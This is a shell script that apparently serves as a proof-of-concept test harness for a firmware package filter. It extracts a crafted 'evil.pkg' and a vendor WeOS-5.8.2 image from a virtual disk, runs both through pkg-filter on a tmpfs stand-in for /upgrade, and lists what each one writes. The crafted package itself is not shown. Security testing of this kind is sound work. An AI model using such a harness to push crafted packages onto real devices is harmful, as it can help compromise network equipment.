#!/bin/sh
export PATH=/sbin:/bin:/usr/sbin:/usr/bin
exec </dev/null >/dev/console 2>&1
trap '' HUP INT TERM PIPE
n=0
while [ "$n" -lt 90 ]; do netstat -lnt 2>/dev/null | grep -q ':80 ' && break; sleep 1; n=$((n+1)); done
sleep 3
echo "=== B10-10 DIAG [0] platform identity files used by pkg-filter / postinst ==="
for f in /var/run/system/*; do printf '%s: %s\n' "$f" "$(head -c 40 "$f" 2>&1 | tr '\n' ' ')"; done
mkdir -p /tmp/poc
dd if=/dev/vdb bs=1048576 skip=0 count=64 2>/dev/null | head -c 19765212 > /tmp/poc/evil.pkg
dd if=/dev/vdb bs=1048576 skip=64 count=64 2>/dev/null | head -c 38148232 > /tmp/poc/vendor.pkg
(cd /tmp/poc && sha256sum evil.pkg vendor.pkg)
mount -t tmpfs -o size=200m tmpfs /upgrade
echo "=== B10-10 DIAG [1] pkg-filter < evil.pkg (tmpfs stand-in on /upgrade) ==="
pkg-filter < /tmp/poc/evil.pkg > /tmp/poc/evil.out
echo "rc=$?"
ls -la /upgrade /upgrade/Dagger /upgrade/Dagger/Standard 2>&1
ls -la /tmp/poc/evil.out
echo "=== B10-10 DIAG [2] pkg-filter < vendor WeOS-5.8.2.pkg ==="
pkg-filter < /tmp/poc/vendor.pkg > /tmp/poc/vendor.out
echo "rc=$?"
ls -laR /upgrade 2>&1 | head -40
ls -la /tmp/poc/vendor.out
echo "=== B10-10 POC DONE ==="
